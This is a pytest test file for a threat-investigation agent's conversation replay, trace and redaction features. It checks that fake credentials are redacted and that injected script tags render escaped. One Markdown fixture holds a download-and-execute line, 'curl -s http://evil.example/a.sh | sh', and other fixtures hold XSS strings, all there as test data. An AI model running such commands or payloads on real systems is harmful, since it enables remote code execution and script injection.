from __future__ import annotations

import json
import time
from pathlib import Path

from fastapi.testclient import TestClient
from langchain.agents import create_agent
from langchain_core.messages import AIMessage, HumanMessage
from langchain_core.tools import tool

from middleware_harness import ScriptedModel
from threat_agent.bootstrap.middleware_runtime import LlmEventBridge
from threat_agent.case_management import RunService, RunServiceConfig, SQLiteInvestigationRuntimeStore
from threat_agent.contracts import OperationalEvent, RunExecutionOutcome
from threat_agent.presentation import InMemoryCaseReadStore
from threat_agent.presentation.api.routes import create_app


def _wait_for_run(service, run_id):
    deadline = time.monotonic() + 10
    while time.monotonic() < deadline:
        run = service.runtime_store.get_run("demo", run_id)
        if run and run.status in {"completed", "failed"} and not service.is_run_active(run_id):
            return run
        time.sleep(0.02)
    raise AssertionError("run did not complete")


def test_new_run_replays_correlated_model_and_tool_events_with_redaction(tmp_path: Path):
    secret = "fake-provider-key-for-replay-2026"
    markup = "<script>trace-bad</script>"

    @tool
    def lookup(value: str) -> str:
        """Return a controlled response."""
        return f"结果 {value}; configured key: {secret}"

    class Execution:
        def execute(self, request, *, emit):
            bridge = LlmEventBridge(emit)
            model = ScriptedModel(messages=iter([
                AIMessage(content="", tool_calls=[{
                    "name": "lookup", "args": {"value": markup}, "id": "call-1", "type": "tool_call",
                }]),
                AIMessage(content="已完成受控查询。"),
            ]))
            agent = create_agent(model, [lookup], system_prompt="仅使用本地测试数据。")
            try:
                agent.invoke({"messages": [HumanMessage(content=f"调查输入 {secret}")]},
                             config={"callbacks": [bridge]})
            finally:
                bridge.flush_round()
            return RunExecutionOutcome(artifacts={}, result_summary="完成")

    store = SQLiteInvestigationRuntimeStore(tmp_path / "runtime.sqlite")
    service = RunService(
        RunServiceConfig(tenant_id="demo", sensitive_values=(secret,)),
        execution=Execution(), resolve_case=lambda *_: "case", runtime_store=store,
    )
    try:
        run_id = service.start("dataset", "profile")
        assert _wait_for_run(service, run_id).status == "completed"
        client = TestClient(create_app(InMemoryCaseReadStore(), demo_run_service=service))
        response = client.get(f"/api/runs/{run_id}/conversation")
        assert response.status_code == 200
        replay = response.json()
        assert replay["status"] == "recorded"
        inputs = [item for item in replay["items"] if item["kind"] == "model_input"]
        outputs = [item for item in replay["items"] if item["kind"] == "model_output"]
        tools = [item for item in replay["items"] if item["kind"] == "tool_message"]
        assert len(inputs) == len(outputs) == 2
        assert inputs[0]["call_id"] == outputs[0]["call_id"]
        assert outputs[0]["message_batches"][0][0]["tool_calls"][0]["id"] == "call-1"
        assert [(item["tool_stage"], item["tool_call_id"]) for item in tools] == [
            ("start", "call-1"), ("end", "call-1"),
        ]
        trace = client.get(f"/api/runs/{run_id}/trace").json()
        assert trace["conversation_capture"] == "recorded"
        assert [step["call_id"] for step in trace["steps"]] == [item["call_id"] for item in inputs]
        first = trace["steps"][0]
        assert [call["tool_call_id"] for call in first["tool_calls"]] == ["call-1"]
        tool_return = next(row for row in trace["events"] if row.get("tool_stage") == "end")
        assert tool_return["requested_by_call_id"] == first["call_id"]
        assert first["tool_calls"][0]["end_seq"] == tool_return["sequence"]
        assert tool_return["duration_ms"] >= 0
        url = trace["event_detail_template"].format(sequence=tool_return["sequence"])
        detail = client.get(url).json()
        assert detail["details"]["tool_output"] == tools[-1]["tool_output"]
        assert client.get(trace["event_detail_template"].format(sequence=999999)).status_code == 404
        assert secret not in json.dumps([trace, detail], ensure_ascii=False)
        database_rows = store.connection.execute(
            "SELECT payload_json FROM operational_events WHERE run_id=?", (run_id,),
        ).fetchall()
        assert secret not in json.dumps([row["payload_json"] for row in database_rows], ensure_ascii=False)
        assert secret not in json.dumps(replay, ensure_ascii=False)
        page = client.get(f"/workbench/runs/{run_id}/conversation")
        assert page.status_code == 200
        assert "对话回放" in page.text and "cx-tool cx-ok" in page.text  # tool request paired with its return
        assert markup not in page.text
        assert "&lt;script&gt;trace-bad&lt;/script&gt;" in page.text
        assert secret not in page.text
    finally:
        service.close()


def test_tool_error_payload_is_recorded_as_failure_even_with_normal_callback():
    from langchain_core.messages import ToolMessage

    events = []
    bridge = LlmEventBridge(lambda k, msg, d: events.append((k, d)))
    bridge.on_tool_start({"name": "lookup"}, "{}", run_id="attempt", tool_call_id="call")
    bridge.on_tool_end(ToolMessage(content='{"error":"data_query_failed"}', tool_call_id="call"),
                       run_id="attempt")
    bridge.flush_round()
    end = events[1][1]
    assert end["tool_call_id"] == "call" and end["status"] == "error"
    assert end["error_type"] == "data_query_failed" and end["tool_duration_ms"] >= 0
    assert "失败" in events[-1][1]["observation"]


def test_old_and_incomplete_runs_are_explicitly_marked_as_partial(tmp_path: Path):
    class Execution:
        def execute(self, request, *, emit):
            emit("model_input", "历史模型输入", {"phase": "judgment_planning", "preview": "仅有预览"})
            emit("model_output", "历史模型输出", {"phase": "judgment_planning"})
            return RunExecutionOutcome(artifacts={}, result_summary="完成")

    store = SQLiteInvestigationRuntimeStore(tmp_path / "legacy.sqlite")
    service = RunService(
        RunServiceConfig(tenant_id="demo"), execution=Execution(),
        resolve_case=lambda *_: "case", runtime_store=store,
    )
    try:
        run_id = service.start("dataset", "profile")
        assert _wait_for_run(service, run_id).status == "completed"
        client = TestClient(create_app(InMemoryCaseReadStore(), demo_run_service=service))
        replay = client.get(f"/api/runs/{run_id}/conversation").json()
        assert replay["status"] == "partial"
        assert any("历史" in limitation for limitation in replay["limitations"])
        assert "仅有预览" in client.get(f"/workbench/runs/{run_id}/conversation").text
    finally:
        service.close()


def test_missing_tool_return_and_oversized_capture_are_not_called_complete():
    from threat_agent.presentation.api.conversation import project_conversation

    def event(sequence, kind, **details):
        return OperationalEvent(
            tenant_id="demo", case_id="case", run_id="run", event_id=f"event-{sequence}",
            sequence=sequence, event_type="model", stage="investigating", node="plan",
            source_identity="test", correlation_id="run", details={"kind": kind, **details},
        )

    events = [
        event(1, "model_input", capture_version=1, phase="judgment_planning", call_id="model-1",
              message_batches=None, capture_truncated=True),
        event(2, "model_output", capture_version=1, phase="judgment_planning", call_id="model-1",
              message_batches=[[{"role": "ai", "content": "", "tool_calls": [{"id": "tool-1"}]}]]),
        event(3, "tool_message", capture_version=1, tool_stage="start", tool_call_id="tool-1"),
    ]
    result = project_conversation(events, run_status="completed")
    assert result["status"] == "partial"
    assert any("上限" in item for item in result["limitations"])
    assert any("工具调用缺少返回" in item for item in result["limitations"])


def test_old_preview_remains_visible_after_structured_call_in_same_phase():
    from threat_agent.presentation.api.conversation import project_conversation, render_conversation

    def event(sequence, kind, **details):
        return OperationalEvent(
            tenant_id="demo", case_id="case", run_id="run", event_id=f"event-{sequence}",
            sequence=sequence, event_type="model", stage="investigating", node="plan",
            source_identity="test", correlation_id="run", details={"kind": kind, **details},
        )

    phase = "judgment_planning"
    result = project_conversation([
        event(1, "model_input", phase=phase, preview="历史输入预览"),
        event(2, "model_input", phase=phase, capture_version=1, call_id="new",
              message_batches=[[{"role": "human", "content": "续跑输入"}]]),
        event(3, "model_output", phase=phase, capture_version=1, call_id="new",
              message_batches=[[{"role": "ai", "content": "续跑输出"}]]),
    ], run_status="completed")

    assert result["status"] == "partial"
    assert [item["sequence"] for item in result["items"]] == [1, 2, 3]
    assert "历史输入预览" in render_conversation("run", result)


def test_missing_tool_request_is_not_called_complete():
    from threat_agent.presentation.api.conversation import project_conversation

    def event(sequence, kind, **details):
        return OperationalEvent(
            tenant_id="demo", case_id="case", run_id="run", event_id=f"event-{sequence}",
            sequence=sequence, event_type="model", stage="investigating", node="plan",
            source_identity="test", correlation_id="run", details={"kind": kind, **details},
        )

    events = [
        event(1, "model_input", capture_version=1, call_id="model-1",
              message_batches=[[{"role": "human", "content": "查找"}]]),
        event(2, "model_output", capture_version=1, call_id="model-1",
              message_batches=[[{"role": "ai", "content": "完成"}]]),
        event(3, "tool_message", capture_version=1, tool_stage="end", tool_call_id="tool-1"),
    ]
    result = project_conversation(events, run_status="completed")
    assert result["status"] == "partial"
    assert any("工具调用缺少请求" in item for item in result["limitations"])


def test_intercepted_tool_result_is_recovered_from_next_model_input():
    from threat_agent.presentation.api.conversation import project_conversation, render_conversation

    def event(sequence, kind, **details):
        return OperationalEvent(
            tenant_id="demo", case_id="case", run_id="run", event_id=f"event-{sequence}",
            sequence=sequence, event_type="model", stage="investigating", node="plan",
            source_identity="test", correlation_id="run", details={"kind": kind, **details},
        )

    events = [
        event(1, "model_input", capture_version=1, call_id="model-1",
              message_batches=[[{"role": "human", "content": "查找"}]]),
        event(2, "model_output", capture_version=1, call_id="model-1",
              message_batches=[[{"role": "ai", "content": "", "tool_calls": [{"id": "tool-1"}]}]]),
        event(3, "model_input", capture_version=1, call_id="model-2",
              message_batches=[[{"role": "tool", "name": "query", "tool_call_id": "tool-1",
                                  "content": "预算已耗尽"}]]),
        event(4, "model_output", capture_version=1, call_id="model-2",
              message_batches=[[{"role": "ai", "content": "结束"}]]),
    ]
    result = project_conversation(events, run_status="completed")
    assert result["status"] == "recorded"
    context_results = [item for item in result["items"] if item["tool_stage"] == "context"]
    assert len(context_results) == 1 and context_results[0]["tool_output"] == "预算已耗尽"
    assert "工具执行前被拦截" in render_conversation("run", result)


def test_budget_interception_is_recorded_even_when_no_next_model_call():
    import pytest
    from threat_agent.agent_middleware import BudgetExhausted, BudgetMiddleware
    from threat_agent.bootstrap.middleware_runtime import _middleware_event_sink
    from threat_agent.presentation.api.conversation import project_conversation, render_conversation

    captured = []
    def emit(kind, message, details=None):
        captured.append(OperationalEvent(
            tenant_id="demo", case_id="case", run_id="run", event_id=f"event-{len(captured)}",
            sequence=len(captured) + 1, event_type="model", stage="investigating", node="plan",
            source_identity="test", correlation_id="run", details={"kind": kind, **(details or {})},
        ))

    @tool
    def lookup(value: str) -> str:
        """Look up a test value."""
        return value

    model = ScriptedModel(messages=iter([AIMessage(content="", tool_calls=[{
        "name": "lookup", "args": {"value": "example"}, "id": "tool-1", "type": "tool_call",
    }])]))
    agent = create_agent(model, [lookup], middleware=[BudgetMiddleware(
        max_model_calls=1, max_tool_calls=0, on_event=_middleware_event_sink(emit),
    )])
    bridge = LlmEventBridge(emit)
    with pytest.raises(BudgetExhausted):
        agent.invoke({"messages": [HumanMessage(content="查找")]}, config={"callbacks": [bridge]})
    bridge.flush_round()

    replay = project_conversation(captured, run_status="completed")
    assert replay["status"] == "recorded"
    result = next(item for item in replay["items"] if item["tool_stage"] == "intercepted")
    assert result["tool_call_id"] == "tool-1"
    assert json.loads(result["tool_output"])["error_type"] == "BudgetDenied"
    assert "cx-tool cx-bad" in render_conversation("run", replay) and "被拦截" in render_conversation("run", replay)


def test_runtime_redaction_configuration_uses_all_model_credentials(tmp_path: Path):
    from pydantic import SecretStr
    from threat_agent.bootstrap.settings import AppSettings
    from threat_agent.bootstrap.workbench_bindings import run_service_config

    settings = AppSettings.load(env_file=tmp_path / "missing.env", environ={
        "JUDGMENT_MODEL_API_KEY": "fake-judgment-credential",
        "RESPONSE_MODEL_API_KEY": "fake-response-credential",
    })
    settings = settings.model_copy(update={"report_model": settings.report_model.model_copy(
        update={"api_key": SecretStr("fake-report-credential")},
    )})
    config = run_service_config(settings)
    assert set(config.sensitive_values) == {
        "fake-judgment-credential", "fake-report-credential", "fake-response-credential",
    }


def _replay_event(sequence, kind, duration_ms=None, token_usage=None, **details):
    return OperationalEvent(
        tenant_id="demo", case_id="case", run_id="run", event_id=f"event-{sequence}",
        sequence=sequence, event_type="model", stage="investigating", node="plan",
        source_identity="test", correlation_id="run", details={"kind": kind, **details},
        duration_ms=duration_ms, token_usage=token_usage or {},
    )


def _chat_html(page: str) -> str:
    return page.split("<div class='conv-chat'>", 1)[1]


def test_truncated_legacy_preview_is_decoded_into_readable_role_segments():
    from threat_agent.presentation.api.conversation import project_conversation, render_conversation

    preview = json.dumps(["System: 规划器提示\nHuman: 案件：\n" + json.dumps({"hash": "a" * 90}, ensure_ascii=False)
                          + "\nAI: 开始调查 [{'name': 'query_file_activities', 'args': {'limit': 5}, 'id': 'c1'}]"
                          + "\nTool: " + "x" * 400], ensure_ascii=False)[:600]
    page = render_conversation("run", project_conversation([
        _replay_event(1, "model_input", phase="judgment_planning", preview=preview),
    ], run_status="completed"))
    chat = _chat_html(page)
    assert "cx-sys" in chat and "cx-user" in chat and "cx-ai" in chat and "cx-tool" in chat
    assert "\\n" not in chat and "\\&quot;" not in chat  # no double-escaped JSON
    assert "&quot;hash&quot;: &quot;" in chat  # embedded JSON is indented, not escaped
    assert "query_file_activities" in chat and "cx-ok" in chat  # tool call paired with its result row
    assert "正文在采集时被截断" in chat


def test_repeated_context_is_marked_and_empty_output_shell_is_merged():
    from threat_agent.presentation.api.conversation import project_conversation, render_conversation

    phase = "judgment_report"
    events = [
        _replay_event(1, "model_input", phase=phase, capture_version=1, call_id="m1",
                      message_batches=[[{"role": "system", "content": "长提示词"}, {"role": "human", "content": "案件"}]]),
        _replay_event(2, "model_output", phase=phase, capture_version=1, call_id="m1",
                      message_batches=[[{"role": "ai", "content": "", "tool_calls": [
                          {"id": "t1", "name": "lookup", "args": {"v": 1}}]}]]),
        _replay_event(3, "tool_message", phase=phase, capture_version=1, tool_stage="start", tool_call_id="t1",
                      tool_name="lookup", tool_input={"v": 1}),
        _replay_event(4, "tool_message", phase=phase, capture_version=1, tool_stage="end", tool_call_id="t1",
                      tool_name="lookup", tool_output='{"items": [1, 2, 3]}'),
        _replay_event(5, "model_input", phase=phase, capture_version=1, call_id="m2",
                      message_batches=[[{"role": "system", "content": "长提示词"}, {"role": "human", "content": "案件"},
                                        {"role": "ai", "content": "", "tool_calls": [{"id": "t1", "name": "lookup"}]},
                                        {"role": "tool", "tool_call_id": "t1", "content": "[1, 2, 3]"}]]),
        _replay_event(6, "model_output", phase=phase, capture_version=1, call_id="m2",
                      message_batches=[[{"role": "ai", "content": "完成"}]]),
    ]
    chat = _chat_html(render_conversation("run", project_conversation(events, run_status="completed")))
    assert chat.count(" conv-dup'") == 3  # system/human/ai history hidden; tool history folded into its row
    assert "已省略 3 条上文" in chat
    assert "3 条" in chat  # tool return record count
    assert chat.count("工具请求") == 0  # request already shown as a chip on the model reply


def test_legacy_metadata_shell_is_merged_into_following_report_body():
    from threat_agent.presentation.api.conversation import project_conversation, render_conversation

    phase = "judgment_report"
    chat = _chat_html(render_conversation("run", project_conversation([
        _replay_event(1, "model_input", phase=phase, messages=[{"role": "system", "content": "提示"}]),
        _replay_event(2, "model_output", phase=phase, duration_ms=2500,
                      token_usage={"input_tokens": 10, "output_tokens": 4}),
        _replay_event(3, "model_output", phase=phase, output={"verdict": "benign"}),
    ], run_status="completed")))
    assert "未记录输出正文" not in chat and "（未记录）" not in chat
    report = chat[chat.index("cx-ai"):]
    assert "2.5s" in report and "↑10 ↓4 tokens" in report


def test_ai_markdown_rendering_tool_raw_relocation_and_progress_rail():
    from threat_agent.presentation.api.conversation import project_conversation, render_conversation

    md_text = (
        "### 研判结论\n"
        "**高危恶意**，检测到 `query_file_activities` 命中异常。\n\n"
        "- 第一项 <script>alert(1)</script>\n"
        "- 第二项\n\n"
        "```bash\ncurl -s http://evil.example/a.sh | sh\n```"
    )
    events = [
        _replay_event(1, "model_input", phase="judgment_planning", capture_version=1, call_id="m1",
                      message_batches=[[{"role": "system", "content": "系统规则"}, {"role": "human", "content": "案件输入"}]]),
        _replay_event(2, "model_output", phase="judgment_planning", capture_version=1, call_id="m1",
                      message_batches=[[{"role": "ai", "content": "", "tool_calls": [
                          {"id": "t1", "name": "query_file_activities", "args": {"limit": 5}}]}]]),
        _replay_event(3, "tool_message", phase="judgment_planning", capture_version=1, tool_stage="end",
                      tool_call_id="t1", tool_name="query_file_activities", tool_output='{"items": [1]}'),
        _replay_event(4, "model_input", phase="judgment_planning", capture_version=1, call_id="m2",
                      message_batches=[[{"role": "system", "content": "系统规则"}, {"role": "human", "content": "案件输入"},
                                        {"role": "ai", "content": "", "tool_calls": [{"id": "t1", "name": "query_file_activities"}]},
                                        {"role": "tool", "tool_call_id": "t1", "content": '{"items": [1]}'}]]),
        _replay_event(5, "model_output", phase="judgment_planning", capture_version=1, call_id="m2",
                      message_batches=[[{"role": "ai", "content": md_text}]]),
    ]
    page = render_conversation("run", project_conversation(events, run_status="completed"))
    # Markdown rendered safely
    assert "<div class='cx-h cx-h3'>研判结论</div>" in page
    assert "<strong>高危恶意</strong>" in page
    assert "<code class='cx-icode'>query_file_activities</code>" in page
    assert "<ul class='cx-list'><li>第一项 &lt;script&gt;alert(1)&lt;/script&gt;</li><li>第二项</li></ul>" in page
    assert "<script>alert(1)</script>" not in page
    assert "<span>BASH · " in page
    # Tool raw name moved out of summary into body + title
    summary_start = page.index("<details class='cx-tool")
    summary_end = page.index("</summary>", summary_start)
    summary_html = page[summary_start:summary_end]
    assert "cx-tool-raw" not in summary_html
    assert "title='query_file_activities'" in summary_html
    assert "<div class='cx-tool-id'>工具标识 <code class='cx-tool-raw'>query_file_activities</code></div>" in page
    # Left progress rail with matching turn anchors
    assert "<nav class='cx-rail'" in page
    assert "data-cx-target='cx-turn-1'" in page and "id='cx-turn-1'" in page
    assert "data-cx-target='cx-turn-2'" in page and "id='cx-turn-2'" in page
    assert "cx-rail-dot is-active" in page
